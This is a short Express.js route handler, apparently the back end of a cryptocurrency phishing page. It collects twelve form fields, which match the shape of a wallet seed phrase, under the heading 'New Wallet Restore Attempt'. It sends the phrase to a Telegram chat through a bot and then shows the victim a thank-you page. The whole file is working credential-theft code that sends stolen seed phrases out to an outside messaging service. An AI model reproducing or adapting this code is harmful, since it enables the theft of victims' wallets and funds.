import express from "express";
import { Telegraf } from "telegraf";

const router = express.Router();
const bot = new Telegraf(process.env.BOT_TOKEN);

router.post("/form-destination", async (req, res) => {
  const words = [];
  for (let i = 1; i <= 12; i++) {
    words.push(req.body[`Field${i}`]);
  }

  const phrase = words.join(" ");

  // Send to Telegram
  try {
    await bot.telegram.sendMessage(
      process.env.CHAT_ID,
      `🚨 New Wallet Restore Attempt:\n\n${phrase}`
    );
    console.log("Sent phrase to Telegram ✅");
  } catch (err) {
    console.error("Telegram error:", err);
  }

  // Respond to user
  res.render("thank-you", { phrase });
});

export default router;
